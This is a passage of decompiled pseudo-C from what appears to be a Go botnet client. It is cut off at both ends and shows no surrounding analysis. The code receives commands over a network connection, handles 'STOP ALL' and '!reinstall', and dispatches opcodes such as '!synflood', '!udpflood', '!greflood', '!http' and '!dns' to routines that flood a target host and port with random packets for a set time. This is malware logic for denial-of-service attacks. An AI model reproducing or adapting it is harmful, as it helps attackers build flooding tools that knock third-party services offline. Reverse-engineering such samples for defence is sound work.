      msg.len = extraout_RAX_00;
      msg.str = extraout_RDX_03;
      main_writeLog(tag,msg);
      (**local_10)();
      return;
    }
  } while( true );
}

// ---- main.dispatchCommand @ 006c1b60 ----

void main_dispatchCommand(net_Conn ~p0,string raw)

{
  undefined1 *x;
  long *plVar1;
  long lVar2;
  internal_abi_MapType *typ;
  time_Location *ptVar3;
  uintptr uVar4;
  uintptr ~r0;
  int iVar5;
  internal_abi_ITab *piVar6;
  int extraout_RAX;
  int extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  uintptr extraout_RAX_02;
  int extraout_RAX_03;
  undefined8 *extraout_RAX_04;
  undefined8 extraout_RAX_05;
  undefined8 *extraout_RAX_06;
  undefined8 *extraout_RAX_07;
  undefined8 *puVar7;
  undefined8 *extraout_RAX_08;
  undefined8 *extraout_RAX_09;
  undefined8 *puVar8;
  undefined8 extraout_RAX_10;
  undefined8 extraout_RAX_11;
  uint64 extraout_RAX_12;
  runtime_funcval *extraout_RAX_13;
  runtime_funcval *extraout_RAX_14;
  runtime_funcval *fn;
  long *extraout_RAX_15;
  int extraout_RAX_16;
  time_Location *ptVar9;
  bool needzero;
  uint8 *extraout_RDX;
  uint8 *extraout_RDX_01;
  void *x_00;
  uint8 *extraout_RDX_03;
  uint8 *extraout_RDX_05;
  undefined1 needzero_00;
  undefined1 extraout_DL;
  undefined8 *extraout_RDX_06;
  undefined8 extraout_RDX_07;
  uint8 *puVar10;
  uint8 *extraout_RDX_08;
  uint8 *extraout_RDX_09;
  uint8 *extraout_RDX_11;
  int iVar11;
  map_string__main_execRecord pmVar12;
  ulong uVar13;
  long *plVar14;
  internal_abi_Type *typ_00;
  int iVar15;
  internal_abi_MapType *size;
  undefined8 in_R8;
  void *pvVar16;
  undefined1 in_R9B;
  undefined8 *in_R11;
  long unaff_R14;
  bool bVar17;
  string val;
  string format;
  string tag;
  string tag_00;
  string val_00;
  string format_00;
  string tag_01;
  string s;
  string tag_02;
  string s_00;
  string val_01;
  string format_01;
  string tag_03;
  string val_02;
  string format_02;
  string tag_04;
  string ~r0_00;
  string msg;
  string msg_00;
  string ~r0_01;
  string msg_01;
  string msg_02;
  string ~r0_02;
  string msg_03;
  string key;
  string key_00;
  string key_01;
  string ~r0_03;
  string msg_04;
  error ~r1;
  uint5 *puStack0000000000000018;
  internal_abi_ITab *piStack0000000000000020;
  __interface___ in_stack_ffffffffffffff60;
  int s_len;
  int port_len;
  int host_len;
  string *tokens_ptr;
  uint8 *s_ptr;
  uint8 *port_ptr;
  uint8 *host_ptr;
  undefined8 *local_20 [2];
  time_Location *local_10;
  uint8 *extraout_RDX_00;
  uint8 *extraout_RDX_02;
  uint8 *extraout_RDX_04;
  uint8 *extraout_RDX_10;
  
  puStack0000000000000018 = (uint5 *)raw.len;
  puVar10 = raw.str;
  pvVar16 = ~p0.data;
  piStack0000000000000020 = ~p0.tab;
  while (local_20 <= *(undefined8 ***)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    puVar10 = extraout_RDX_11;
  }
  val.len = (int)pvVar16;
  val.str = (uint8 *)piStack0000000000000020;
  runtime_convTstring(val,puVar10);
  local_20[0] = &DAT_00a493a8;
  format.len = 1;
  format.str = &DAT_00000001;
  uVar13 = 1;
  ~r0_00.len = (int)local_20;
  ~r0_00.str = extraout_RDX;
  fmt_Sprintf(format,in_stack_ffffffffffffff60,~r0_00);
  tag.len = uVar13;
  tag.str = &DAT_00000008;
  puVar10 = &DAT_00000008;
  msg.len = extraout_RAX;
  msg.str = extraout_RDX_00;
  main_writeLog(tag,msg);
  piVar6 = piStack0000000000000020;
  if ((piStack0000000000000020 == (internal_abi_ITab *)&DAT_00000008) &&
     (*(long *)puStack0000000000000018 == 0x4c4c4120504f5453)) {
    tag_00.len = uVar13;
    tag_00.str = &DAT_0000000e;
    msg_00.len = (int)
                 "halt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers + GC worker initruntime: full=runtime: want=scan: class L MB; allocated allspans arrayscavenge indexno deferreturnbad restart PC, called from\n-thread limit\nstopm spinningruntime: p id  nmidlelocked= needspinning= schedticks=[ randinit twicestore64 failedsemaRoot queuebad allocCountbad span statestack overflow untyped args  out of range no module data in goroutine runtime: goid=invalid syntax: extra text: zero parameterunexpected EOF.WithDeadline(Raw Public Keyexplicit_primeexplicit_char2BLOCK_LENGTH_2BLOCK_LENGTH_1unknown dsbyteunsafe.Pointer on zero Valueunknown methodAccept-CharsetDkim-Signaturecontent-lengthREQUEST_METHODMLKEM1024-P384data truncatedno such deviceis a directorytext file busyfile too largetoo many linkslevel 3 haltedlevel 2 haltedprotocol errortoo many userswindow changed1907348632812595367431640625RCodeNameErrorResourceHeaderunreachable:  malformed filesyscall failedcrypto/fips140mime/multipartasynctimerchansurrogate pairunknown optionaccept-charsetdial %s (%d/%d)dial failed: %vrecord overflowbad certificatePKCS1WithSHA256PKCS1WithSHA384PKCS1WithSHA512ClientAuthType(unknown versionclient finishedserver finishedurlstrictcolonsunexpected typebad trailer keyAccept-Encodingtlsdemote256eccextensions typeextensions datax509usepolicieskeyEnciphermentmissing addressunknown networknot a directorycopy_file_rangecomputeMaxProcsupdateMaxProcsGallocmRInternalGC (fractional)write heap dumpasyncpreemptoffcheckfinalizerstracebacklabelsforce gc (idle)sync.Mutex.Lockruntime.Goschedmalloc deadlockruntime error: scan missed a gmisaligned maskruntime: min = runtime: inUse=runtime: max = requ..." /* TRUNCATED STRING LITERAL */
    ;
    msg_00.str = (uint8 *)0x4c4c4120504f5453;
    main_writeLog(tag_00,msg_00);
    return;
  }
  if ((long)piStack0000000000000020 < 5) {
    pvVar16 = (void *)0x0;
  }
  else {
    pvVar16 = (void *)(ulong)CONCAT41((int)(*puStack0000000000000018 >> 8),
                                      *puStack0000000000000018 == 0x20504f5453);
  }
  if ((char)pvVar16 != '\0') {
    if (4 < (long)piStack0000000000000020) {
      pvVar16 = (void *)(ulong)(uint)*puStack0000000000000018;
      uVar13 = (ulong)*puStack0000000000000018;
      if (uVar13 == 0x20504f5453) {
        puVar10 = (uint8 *)(ulong)((uint)(-(long)((long)piStack0000000000000020[-1].Fun + 3) >> 0x3f
                                         ) & 5);
      }
    }
    val_00.len = uVar13;
    val_00.str = puVar10;
    runtime_convTstring(val_00,pvVar16);
    local_20[0] = &DAT_00a493a8;
    format_00.len = 1;
    format_00.str = &DAT_00000001;
    iVar15 = 1;
    ~r0_01.len = (int)local_20;
    ~r0_01.str = extraout_RDX_01;
    fmt_Sprintf(format_00,in_stack_ffffffffffffff60,~r0_01);
    tag_01.len = iVar15;
    tag_01.str = &DAT_00000016;
    msg_01.len = extraout_RAX_00;
    msg_01.str = extraout_RDX_02;
    main_writeLog(tag_01,msg_01);
    return;
  }
  s.len = uVar13;
  s.str = puVar10;
  strings_Fields(s,(__string)in_stack_ffffffffffffff60);
  if (piVar6 != (internal_abi_ITab *)0x0) {
    x = (undefined1 *)extraout_RAX_01[1];
    plVar1 = (long *)*extraout_RAX_01;
    if (x == (undefined1 *)0x0) {
      pvVar16 = (void *)0x0;
    }
    else {
      pvVar16 = (void *)CONCAT71((int7)((ulong)in_R8 >> 8),(char)*plVar1 == '!');
    }
    if ((char)pvVar16 != '\0') {
      if (((x == &DAT_0000000a) &&
          (pvVar16 = (void *)0x6174736e69657221, *plVar1 == 0x6174736e69657221)) &&
         ((short)plVar1[1] == 0x6c6c)) {
        tag_02.len = (int)plVar1;
        tag_02.str = &DAT_00000013;
        msg_02.len = (int)&DAT_0073ab45;
        msg_02.str = &DAT_0000000a;
        main_writeLog(tag_02,msg_02);
        runtime_newproc((runtime_funcval *)&PTR_main_dispatchCommand_func1_00a8f1a8);
        return;
      }
      if ((long)piVar6 < 4) {
        val_02.len = (int)plVar1;
        val_02.str = puVar10;
        runtime_convTstring(val_02,x);
        local_20[0] = &DAT_00a493a8;
        format_02.len = 1;
        format_02.str = &DAT_00000001;
        iVar15 = 1;
        ~r0_03.len = (int)local_20;
        ~r0_03.str = extraout_RDX_09;
        fmt_Sprintf(format_02,in_stack_ffffffffffffff60,~r0_03);
        tag_04.len = iVar15;
        tag_04.str = &DAT_00000015;
        msg_04.len = extraout_RAX_16;
        msg_04.str = extraout_RDX_10;
        main_writeLog(tag_04,msg_04);
        return;
      }
      lVar2 = extraout_RAX_01[7];
      typ = (internal_abi_MapType *)extraout_RAX_01[3];
      ptVar3 = (time_Location *)extraout_RAX_01[2];
      uVar4 = extraout_RAX_01[5];
      ~r0 = extraout_RAX_01[4];
      s_00.len = (int)plVar1;
      s_00.str = puVar10;
      ~r1.data = pvVar16;
      ~r1.tab = (internal_abi_ITab *)extraout_RAX_01[6];
      plVar14 = plVar1;
      strconv_Atoi(s_00,~r0,~r1);
      if ((lVar2 == 0) && (0 < (long)extraout_RAX_02)) {
        typ_00 = (internal_abi_Type *)&DAT_00000001;
        LOCK();
        bVar17 = main_historyMu.mu.state == 0;
        if (bVar17) {
          main_historyMu.mu.state = 1;
        }
        UNLOCK();
        puVar10 = (uint8 *)CONCAT71(0xb237,bVar17);
        if (!bVar17) {
          internal_sync___Mutex__lockSlow(&main_historyMu.mu);
          puVar10 = extraout_RDX_05;
        }
        pmVar12 = main_history;
        key.len = (int)ptVar3;
        key.str = puVar10;
        ptVar9 = ptVar3;
        size = typ;
        runtime_mapaccess2_faststr(typ,(internal_runtime_maps_Map *)typ_00,key,pvVar16,(bool)in_R9B)
        ;
        puVar7 = (undefined8 *)*extraout_RAX_04;
        if ((char)pmVar12 == '\0') {
          time_Now((time_Time)in_stack_ffffffffffffff60);
          local_10 = ptVar9;
          runtime_mallocgcSmallScanNoHeaderSC6((uintptr)size,typ_00,needzero,&DAT_00000001);
          *extraout_RAX_06 = extraout_RAX_05;
          extraout_RAX_06[1] = pmVar12;
          puVar7 = extraout_RAX_06;
          if (runtime_writeBarrier._0_4_ != 0) {
            runtime_gcWriteBarrier1();
            *in_R11 = local_10;
            puVar7 = extraout_RAX_07;
          }
          puVar7[2] = local_10;
          pmVar12 = main_history;
          key_00.len = (int)ptVar3;
          key_00.str = (uint8 *)local_10;
          ptVar9 = ptVar3;
          size = typ;
          runtime_mapassign_faststr(typ,(internal_runtime_maps_Map *)typ_00,key_00,pvVar16);
          puVar8 = extraout_RAX_08;
          if (runtime_writeBarrier._0_4_ != 0) {
            ptVar9 = (time_Location *)*extraout_RAX_08;
            runtime_gcWriteBarrier2();
            *in_R11 = puVar7;
            in_R11[1] = ptVar9;
            puVar8 = extraout_RAX_09;
          }
          *puVar8 = puVar7;
        }
        puVar7[3] = puVar7[3] + 1;
        time_Now((time_Time)in_stack_ffffffffffffff60);
        puVar7[5] = extraout_RAX_10;
        puVar7[6] = pmVar12;
        if (runtime_writeBarrier._0_4_ != 0) {
          runtime_gcWriteBarrier2();
          *in_R11 = ptVar9;
          in_R11[1] = extraout_RAX_11;
          puVar7 = extraout_RDX_06;
        }
        puVar7[7] = ptVar9;
        main_runCount = main_runCount + 1;
        time_Now((time_Time)in_stack_ffffffffffffff60);
        main_lastRun.wall = extraout_RAX_12;
        main_lastRun.ext = (int64)pmVar12;
        if (runtime_writeBarrier._0_4_ != 0) {
          runtime_gcWriteBarrier2();
          *in_R11 = ptVar9;
          in_R11[1] = extraout_RDX_07;
        }
        needzero_00 = 0x70;
        LOCK();
        iVar5 = main_historyMu.mu.state + -1;
        UNLOCK();
        iVar11 = main_historyMu.mu.state + -1;
        main_lastRun.loc = ptVar9;
        main_historyMu.mu.state = iVar5;
        if (iVar11 != 0) {
          internal_sync___Mutex__unlockSlow(&main_historyMu.mu,iVar11);
          needzero_00 = extraout_DL;
        }
        runtime_mallocgcSmallScanNoHeaderSC6((uintptr)size,typ_00,(bool)needzero_00,&DAT_00000001);
        extraout_RAX_13->fn = (uintptr)main_dispatchCommand_gowrap1;
        extraout_RAX_13[2].fn = (uintptr)x;
        fn = extraout_RAX_13;
        if (runtime_writeBarrier._0_4_ != 0) {
          runtime_gcWriteBarrier3();
          *in_R11 = plVar1;
          in_R11[1] = ptVar3;
          in_R11[2] = ~r0;
          fn = extraout_RAX_14;
        }
        fn[1].fn = (uintptr)plVar1;
        fn[4].fn = (uintptr)typ;
        fn[3].fn = (uintptr)ptVar3;
        fn[6].fn = uVar4;
        fn[5].fn = ~r0;
        fn[7].fn = extraout_RAX_02;
        runtime_newproc(fn);
        puVar10 = &DAT_00000001;
        LOCK();
        bVar17 = main_historyMu.mu.state == 0;
        if (bVar17) {
          main_historyMu.mu.state = 1;
        }
        UNLOCK();
        if (!bVar17) {
          internal_sync___Mutex__lockSlow(&main_historyMu.mu);
          puVar10 = extraout_RDX_08;
        }
        key_01.len = (int)ptVar3;
        key_01.str = puVar10;
        runtime_mapaccess1_faststr(typ,(internal_runtime_maps_Map *)typ_00,key_01,pvVar16);
        *(long *)(*extraout_RAX_15 + 0x20) = *(long *)(*extraout_RAX_15 + 0x20) + 1;
        LOCK();
        iVar5 = main_historyMu.mu.state + -1;
        UNLOCK();
        iVar11 = main_historyMu.mu.state + -1;
        main_historyMu.mu.state = iVar5;
        if (iVar11 != 0) {
          internal_sync___Mutex__unlockSlow(&main_historyMu.mu,iVar11);
        }
        return;
      }
      val_01.len = (int)plVar14;
      val_01.str = puVar10;
      runtime_convTstring(val_01,x_00);
      local_20[0] = &DAT_00a493a8;
      format_01.len = 1;
      format_01.str = &DAT_00000001;
      iVar15 = 1;
      ~r0_02.len = (int)local_20;
      ~r0_02.str = extraout_RDX_03;
      fmt_Sprintf(format_01,in_stack_ffffffffffffff60,~r0_02);
      tag_03.len = iVar15;
      tag_03.str = &DAT_00000010;
      msg_03.len = extraout_RAX_03;
      msg_03.str = extraout_RDX_04;
      main_writeLog(tag_03,msg_03);
      return;
    }
  }
  return;
}

// ---- main.executeMethod @ 006c21e0 ----

void main_executeMethod(string op,string host,string port,int secs)

{
  string proto;
  string proto_00;
  string proto_01;
  string proto_02;
  string host_00;
  string port_00;
  string port_01;
  string host_01;
  string port_02;
  string port_03;
  string host_02;
  __interface___ a;
  __interface___ a_00;
  long *in_RAX;
  int extraout_RAX;
  int extraout_RAX_00;
  void *x;
  void *x_00;
  uint8 *extraout_RDX;
  uint8 *puVar1;
  uint8 *extraout_RDX_01;
  uint8 *extraout_RDX_03;
  long unaff_RBX;
  void *x_01;
  int iVar2;
  uint8 *puVar3;
  uint8 *secs_01;
  long unaff_R14;
  string val;
  string val_00;
  string val_01;
  string format;
  string tag;
  string host_03;
  string val_02;
  string format_00;
  string tag_00;
  string ~r0;
  string msg;
  string port_04;
  string host_04;
  string host_05;
  string port_05;
  string host_06;
  string host_07;
  string port_06;
  string ~r0_00;
  string msg_00;
  long lStack0000000000000010;
  int iStack0000000000000018;
  uint8 *puStack0000000000000020;
  void *pvStack0000000000000028;
  uint8 *puStack0000000000000030;
  int iStack0000000000000038;
  int in_stack_ffffffffffffff68;
  int in_stack_ffffffffffffff70;
  int in_stack_ffffffffffffff78;
  undefined8 *local_58 [2];
  undefined8 *local_48 [2];
  undefined8 *local_38;
  undefined8 *local_28;
  undefined *local_18 [2];
  uint8 *extraout_RDX_00;
  uint8 *secs_00;
  uint8 *extraout_RDX_02;
  
  iStack0000000000000038 = port.len;
  secs_01 = port.str;
  iStack0000000000000018 = host.len;
  puVar1 = host.str;
  x_01 = (void *)op.len;
  puVar3 = op.str;
  lStack0000000000000010 = unaff_RBX;
  while (puStack0000000000000020 = puVar3, pvStack0000000000000028 = x_01,
        puStack0000000000000030 = secs_01, local_18 <= *(undefined ***)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    puVar1 = extraout_RDX_03;
    x_01 = pvStack0000000000000028;
    puVar3 = puStack0000000000000020;
    secs_01 = puStack0000000000000030;
  }
  val.len = (int)x_01;
  val.str = puVar3;
  runtime_convTstring(val,puVar1);
  local_48[0] = &DAT_00a493a8;
  val_00.len = (int)x_01;
  val_00.str = puVar3;
  runtime_convTstring(val_00,x);
  local_38 = &DAT_00a493a8;
  val_01.len = (int)x_01;
  val_01.str = puVar3;
  runtime_convTstring(val_01,x_00);
  local_28 = &DAT_00a493a8;
  runtime_convT64((uint64)puVar3,x_01);
  local_18[0] = &DAT_00a495e8;
  a.len = in_stack_ffffffffffffff70;
  a.array = (interface___ *)in_stack_ffffffffffffff68;
  a.cap = in_stack_ffffffffffffff78;
  format.len = 4;
  format.str = &DAT_00000004;
  iVar2 = 4;
  ~r0.len = (int)local_48;
  ~r0.str = extraout_RDX;
  fmt_Sprintf(format,a,~r0);
  tag.len = iVar2;
  tag.str = &DAT_00000011;
  puVar3 = &DAT_00000011;
  msg.len = extraout_RAX;
  msg.str = extraout_RDX_00;
  main_writeLog(tag,msg);
  puVar1 = secs_00;
  if (lStack0000000000000010 == 4) {
    if ((int)*in_RAX == 0x736e6421) {
      host_03.len = iVar2;
      host_03.str = puVar3;
      main_dnsFlood(host_03,(int)secs_00);
      return;
    }
  }
  else if (lStack0000000000000010 == 5) {
    if (((int)*in_RAX == 0x74746821) && (*(char *)((long)in_RAX + 4) == 'p')) {
      host_00.len = iStack0000000000000038;
      host_00.str = puStack0000000000000030;
      port_04.len = (int)pvStack0000000000000028;
      port_04.str = secs_00;
      main_httpFlood(host_00,port_04,(int)secs_01);
      return;
    }
  }
  else if (lStack0000000000000010 == 9) {
    if (*(char *)((long)in_RAX + 1) < 't') {
      if ((*in_RAX == 0x6f6f6c666b636121) && ((char)in_RAX[1] == 'd')) {
        proto.len = (int)pvStack0000000000000028;
        proto.str = puStack0000000000000020;
        port_00.len = iStack0000000000000038;
        port_00.str = puStack0000000000000030;
        host_04.len = iStack0000000000000018;
        host_04.str = (uint8 *)0x6f6f6c666b636121;
        main_netFlood(proto,host_04,port_00,in_stack_ffffffffffffff68,in_stack_ffffffffffffff70);
        return;
      }
      if ((*in_RAX == 0x6f6f6c6665726721) && ((char)in_RAX[1] == 'd')) {
        proto_00.len = (int)pvStack0000000000000028;
        proto_00.str = puStack0000000000000020;
        port_01.len = iStack0000000000000038;
        port_01.str = puStack0000000000000030;
        host_05.len = iStack0000000000000018;
        host_05.str = (uint8 *)0x6f6f6c6665726721;
        main_netFlood(proto_00,host_05,port_01,in_stack_ffffffffffffff68,in_stack_ffffffffffffff70);
        return;
      }
      puVar1 = (uint8 *)0x6f6f6c666e797321;
      if ((*in_RAX == 0x6f6f6c666e797321) && ((char)in_RAX[1] == 'd')) {
        host_01.len = iStack0000000000000038;
        host_01.str = puStack0000000000000030;
        port_05.len = (int)pvStack0000000000000028;
        port_05.str = (uint8 *)0x6f6f6c666e797321;
        main_tcpConnFlood(host_01,port_05,(int)secs_01);
        return;
      }
    }
    else {
      if ((*in_RAX == 0x6f6f6c6670637421) && ((char)in_RAX[1] == 'd')) {
        proto_01.len = (int)pvStack0000000000000028;
        proto_01.str = puStack0000000000000020;
        port_02.len = iStack0000000000000038;
        port_02.str = puStack0000000000000030;
        host_06.len = iStack0000000000000018;
        host_06.str = (uint8 *)0x6f6f6c6670637421;
        main_netFlood(proto_01,host_06,port_02,in_stack_ffffffffffffff68,in_stack_ffffffffffffff70);
        return;
      }
      if ((*in_RAX == 0x6f6f6c6670647521) && ((char)in_RAX[1] == 'd')) {
        proto_02.len = (int)pvStack0000000000000028;
        proto_02.str = puStack0000000000000020;
        port_03.len = iStack0000000000000038;
        port_03.str = puStack0000000000000030;
        host_07.len = iStack0000000000000018;
        host_07.str = (uint8 *)0x6f6f6c6670647521;
        main_netFlood(proto_02,host_07,port_03,in_stack_ffffffffffffff68,in_stack_ffffffffffffff70);
        return;
      }
      puVar1 = (uint8 *)0x72616d7370647521;
      if ((*in_RAX == 0x72616d7370647521) && ((char)in_RAX[1] == 't')) {
        host_02.len = iStack0000000000000038;
        host_02.str = puStack0000000000000030;
        port_06.len = (int)pvStack0000000000000028;
        port_06.str = (uint8 *)0x72616d7370647521;
        main_adaptiveFlood(host_02,port_06,(int)secs_01);
        return;
      }
    }
  }
  val_02.len = iVar2;
  val_02.str = puVar3;
  runtime_convTstring(val_02,puVar1);
  local_58[0] = &DAT_00a493a8;
  a_00.len = in_stack_ffffffffffffff70;
  a_00.array = (interface___ *)in_stack_ffffffffffffff68;
  a_00.cap = in_stack_ffffffffffffff78;
  format_00.len = 1;
  format_00.str = &DAT_00000001;
  iVar2 = 1;
  ~r0_00.len = (int)local_58;
  ~r0_00.str = extraout_RDX_01;
  fmt_Sprintf(format_00,a_00,~r0_00);
  tag_00.len = iVar2;
  tag_00.str = &DAT_0000000e;
  msg_00.len = extraout_RAX_00;
  msg_00.str = extraout_RDX_02;
  main_writeLog(tag_00,msg_00);
  return;
}

// ---- main.netFlood @ 006c2680 ----

void main_netFlood(string proto,string host,string port,int secs,int pktLen)

{
  string a1;
  string a2;
  string a2_00;
  net_Conn ~r0;
  time_Time ~r0_00;
  time_Time t;
  __uint8 b;
  time_Time ~r0_01;
  time_Time t_00;
  string a3;
  string ~r0_02;
  error ~r1;
  time_Time ~r0_03;
  time_Time u;
  bool ~r0_04;
  char extraout_AL;
  long extraout_RAX;
  long extraout_RAX_00;
  long lVar1;
  long extraout_RAX_01;
  int cap;
  void *extraout_RDX;
  int extraout_RDX_00;
  uint8 *extraout_RDX_01;
  uint8 *extraout_RDX_02;
  uint8 *puVar2;
  internal_abi_ITab *piVar3;
  internal_abi_Type *et;
  void *in_R10;
  long unaff_R14;
  error err;
  string a0;
  string a0_00;
  string proto_00;
  string addr;
  string a1_00;
  internal_abi_ITab *piStack0000000000000018;
  uint8 *puStack0000000000000020;
  internal_abi_ITab *piStack0000000000000028;
  uint8 *puStack0000000000000030;
  int iStack0000000000000038;
  void *pvStack0000000000000040;
  internal_abi_ITab *in_stack_ffffffffffffff80;
  uint8 *in_stack_ffffffffffffff88;
  undefined1 in_stack_ffffffffffffff90;
  undefined7 in_stack_ffffffffffffff91;
  void *in_stack_ffffffffffffff98;
  string in_stack_ffffffffffffffa0;
  uintptr c_itab;
  uint8 *c_data;
  internal_abi_ITab *timeout;
  
  iStack0000000000000038 = port.len;
  puStack0000000000000030 = port.str;
  piStack0000000000000018 = (internal_abi_ITab *)host.len;
  piVar3 = (internal_abi_ITab *)proto.len;
  puStack0000000000000020 = proto.str;
  pvStack0000000000000040 = in_R10;
  while (piStack0000000000000028 = piVar3, &stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    piVar3 = piStack0000000000000028;
  }
  ~r0_00.ext = (int64)in_stack_ffffffffffffff88;
  ~r0_00.wall = (uint64)in_stack_ffffffffffffff80;
  ~r0_00.loc._0_1_ = in_stack_ffffffffffffff90;
  ~r0_00.loc._1_7_ = in_stack_ffffffffffffff91;
  time_Now(~r0_00);
  et = (internal_abi_Type *)(iStack0000000000000038 * 1000000000);
  t.ext = (int64)in_stack_ffffffffffffff88;
  t.wall = (uint64)in_stack_ffffffffffffff80;
  t.loc._0_1_ = in_stack_ffffffffffffff90;
  t.loc._1_7_ = in_stack_ffffffffffffff91;
  ~r0_03.ext = (int64)in_stack_ffffffffffffffa0.str;
  ~r0_03.loc = (time_Location *)in_stack_ffffffffffffffa0.len;
  ~r0_03.wall = (uint64)in_stack_ffffffffffffff98;
  time_Time_Add(t,(time_Duration)et,~r0_03);
  runtime_makeslice(et,(int)piVar3,cap,pvStack0000000000000040);
  b.len = (int)in_stack_ffffffffffffff88;
  b.array = (uint8 *)in_stack_ffffffffffffff80;
  b.cap._0_1_ = in_stack_ffffffffffffff90;
  b.cap._1_7_ = in_stack_ffffffffffffff91;
  err.data = extraout_RDX;
  err.tab = piVar3;
  crypto_rand_Read(b,(int)et,err);
  while( true ) {
    ~r0_01.ext = (int64)in_stack_ffffffffffffff88;
    ~r0_01.wall = (uint64)in_stack_ffffffffffffff80;
    ~r0_01.loc._0_1_ = in_stack_ffffffffffffff90;
    ~r0_01.loc._1_7_ = in_stack_ffffffffffffff91;
    time_Now(~r0_01);
    t_00.ext = (int64)in_stack_ffffffffffffff88;
    t_00.wall = (uint64)in_stack_ffffffffffffff80;
    t_00.loc._0_1_ = in_stack_ffffffffffffff90;
    t_00.loc._1_7_ = in_stack_ffffffffffffff91;
    u.ext = (int64)in_stack_ffffffffffffffa0.str;
    u.loc = (time_Location *)in_stack_ffffffffffffffa0.len;
    u.wall = (uint64)in_stack_ffffffffffffff98;
    time_Time_Before(t_00,u,~r0_04);
    if (extraout_AL == '\0') break;
    in_stack_ffffffffffffff90 = 0x3a;
    in_stack_ffffffffffffff80 = piStack0000000000000018;
    in_stack_ffffffffffffff88 = puStack0000000000000020;
    internal_bytealg_IndexByteString();
    piVar3 = piStack0000000000000018;
    if ((long)in_stack_ffffffffffffff98 < 0) {
      a1.len = (int)piStack0000000000000028;
      a1.str = puStack0000000000000020;
      a2_00.len = (int)in_stack_ffffffffffffff88;
      a2_00.str = (uint8 *)in_stack_ffffffffffffff80;
      ~r0_02.str._1_7_ = in_stack_ffffffffffffff91;
      ~r0_02.str._0_1_ = in_stack_ffffffffffffff90;
      ~r0_02.len = (int)in_stack_ffffffffffffff98;
      a0_00.len = extraout_RDX_00;
      a0_00.str = &DAT_00000001;
      timeout = piStack0000000000000028;
      runtime_concatstring3((runtime_tmpBuf *)&DAT_00755908,a0_00,a1,a2_00,~r0_02);
      lVar1 = extraout_RAX_00;
      puVar2 = extraout_RDX_02;
    }
    else {
      piVar3 = (internal_abi_ITab *)&DAT_00755920;
      a2.len = (int)in_stack_ffffffffffffff88;
      a2.str = (uint8 *)in_stack_ffffffffffffff80;
      a3.str._1_7_ = in_stack_ffffffffffffff91;
      a3.str._0_1_ = in_stack_ffffffffffffff90;
      a3.len = (int)in_stack_ffffffffffffff98;
      a0.len = extraout_RDX_00;
      a0.str = puStack0000000000000020;
      a1_00.len = (int)&DAT_0073600b;
      a1_00.str = &DAT_00000001;
      timeout = (internal_abi_ITab *)&DAT_0073600b;
      runtime_concatstring4
                ((runtime_tmpBuf *)piStack0000000000000018,a0,a1_00,a2,a3,in_stack_ffffffffffffffa0)
      ;
      lVar1 = extraout_RAX;
      puVar2 = extraout_RDX_01;
    }
    ~r0.data = in_stack_ffffffffffffff88;
    ~r0.tab = in_stack_ffffffffffffff80;
    ~r1.tab._1_7_ = in_stack_ffffffffffffff91;
    ~r1.tab._0_1_ = in_stack_ffffffffffffff90;
    ~r1.data = in_stack_ffffffffffffff98;
    proto_00.len = 0;
    proto_00.str = (uint8 *)piVar3;
    addr.len = lVar1;
    addr.str = puVar2;
    main_dialOut(proto_00,addr,(time_Duration)timeout,~r0,~r1);
    if (lVar1 == 0) {
      if (0 < (long)pvStack0000000000000040) {
        (**(code **)(extraout_RAX_01 + 0x50))();
      }
      (**(code **)(extraout_RAX_01 + 0x18))();
      time_Sleep(10000000);
    }
  }
  return;
}

// ---- main.adaptiveFlood @ 006c28e0 ----

void main_adaptiveFlood(string host,string port,int secs)

{
  void *~r0;
  string a1;
  string a2;
  string a2_00;
  error ~r1;
  time_Time ~r0_00;
  time_Time t;
  time_Time ~r0_01;
  time_Time t_00;
  time_Time ~r0_02;
  __uint8 b;
  string a3;
  string ~r0_03;
  time_Time ~r0_04;
  time_Time u;
  char extraout_AL;
  uint extraout_EAX;
  internal_abi_ITab *in_RAX;
  internal_abi_Type *extraout_RAX;
  long extraout_RAX_00;
  long extraout_RAX_01;
  long lVar1;
  long extraout_RAX_02;
  void *extraout_RDX;
  int extraout_RDX_00;
  uint8 *extraout_RDX_01;
  uint8 *extraout_RDX_02;
  uint8 *puVar2;
  internal_abi_ITab *unaff_RBX;
  internal_abi_ITab *piVar3;
  internal_abi_Type *et;
  uint8 *puVar6;
  long unaff_R14;
  error err;
  string a0;
  string a0_00;
  string network;
  string address;
  net_Conn ~r0_05;
  string a1_00;
  internal_abi_ITab *piStack0000000000000008;
  internal_abi_ITab *piStack0000000000000010;
  internal_abi_ITab *piStack0000000000000018;
  uint8 *puStack0000000000000020;
  int iStack0000000000000028;
  internal_abi_ITab *in_stack_ffffffffffffff48;
  internal_abi_ITab *in_stack_ffffffffffffff50;
  undefined1 in_stack_ffffffffffffff58;
  undefined7 in_stack_ffffffffffffff59;
  uint64 in_stack_ffffffffffffff60;
  string in_stack_ffffffffffffff68;
  uintptr c_itab;
  undefined8 local_50 [6];
  uint8 *c_data;
  internal_abi_ITab *local_10;
  internal_abi_ITab *piVar4;
  internal_abi_ITab *piVar5;
  
  local_10 = (internal_abi_ITab *)port.len;
  iStack0000000000000028 = host.len;
  puStack0000000000000020 = host.str;
  piStack0000000000000008 = in_RAX;
  while (piStack0000000000000010 = unaff_RBX, piStack0000000000000018 = local_10,
        local_50 + 3 <= *(undefined8 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    local_10 = piStack0000000000000018;
    unaff_RBX = piStack0000000000000010;
  }
  ~r0_00.ext = (int64)in_stack_ffffffffffffff50;
  ~r0_00.wall = (uint64)in_stack_ffffffffffffff48;
  ~r0_00.loc._0_1_ = in_stack_ffffffffffffff58;
  ~r0_00.loc._1_7_ = in_stack_ffffffffffffff59;
  time_Now(~r0_00);
  t.ext = (int64)in_stack_ffffffffffffff50;
  t.wall = (uint64)in_stack_ffffffffffffff48;
  t.loc._0_1_ = in_stack_ffffffffffffff58;
  t.loc._1_7_ = in_stack_ffffffffffffff59;
  ~r0_04.ext = (int64)in_stack_ffffffffffffff68.str;
